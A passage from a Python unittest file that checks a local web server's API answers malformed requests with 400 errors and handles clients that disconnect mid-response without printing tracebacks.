            dict(server.GET_ROUTES, **{"/api/configs": lambda app, query: {"text": "cut \ud83d"}}),
        )
        self.assertEqual(self.get("/api/configs"), (200, {"text": "cut ?"}))

    def test_bad_request_values_are_the_requests_fault_not_a_server_error(self):
        started = self.record_starts()
        self.swap(
            server, "ROOT", self.root
        )  # A demo that started after all would not land in the checkout.
        terminal = io.StringIO()
        with contextlib.redirect_stderr(terminal):
            self.assertEqual(
                self.get("/api/job/log", id="x", offset="abc"),
                (400, {"error": "'offset' must be a whole number."}),
            )
            self.assertEqual(self.get("/api/file", path="a\x00b")[0], 400)
            self.assertEqual(self.get("/api/config", path="a\x00b.yaml")[0], 400)
            self.assertEqual(self.post("/api/export", config=["w.yaml"])[0], 400)
            self.assertEqual(self.post("/api/config/preview", form="text")[0], 400)
            self.assertEqual(self.post("/api/job/start", kind="demo", rounds="many")[0], 400)
            self.assertEqual(self.request("POST", "/api/export", body="[" * 100000)[0], 400)
        self.assertEqual((terminal.getvalue(), started), ("", []))

    def test_a_browser_that_goes_away_leaves_no_traceback(self):
        release = threading.Event()

        def slow(app, query):
            release.wait(10)
            return {"padding": "x" * 4_000_000}

        self.swap(server, "GET_ROUTES", dict(server.GET_ROUTES, **{"/api/configs": slow}))
        terminal = io.StringIO()
        with contextlib.redirect_stderr(terminal):
            sock = socket.create_connection(("127.0.0.1", self.port), timeout=10)
            sock.sendall(
                f"GET /api/configs HTTP/1.1\r\nHost: 127.0.0.1:{self.port}\r\nX-MH-Token: {self.token}\r\n\r\n".encode()
            )
            time.sleep(0.2)
            linger = struct.pack("hh" if os.name == "nt" else "ii", 1, 0)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, linger)
            sock.close()  # Reset, as a closed tab does: the answer has nowhere to go.
            release.set()
            time.sleep(0.5)
            try:
                raise BrokenPipeError(32, "Broken pipe")
            except BrokenPipeError:
                self.server.handle_error(None, ("127.0.0.1", 1))
            try:
                raise RuntimeError("something else")
            except RuntimeError:
                self.server.handle_error(None, ("127.0.0.1", 1))
            self.assertEqual(self.get("/api/bootstrap")[0], 200)
        printed = terminal.getvalue()
        self.assertEqual(len(printed.splitlines()), 1, printed)
        self.assertIn("RuntimeError: something else", printed)
        self.assertNotIn("Traceback", printed)


if __name__ == "__main__":
    unittest.main()
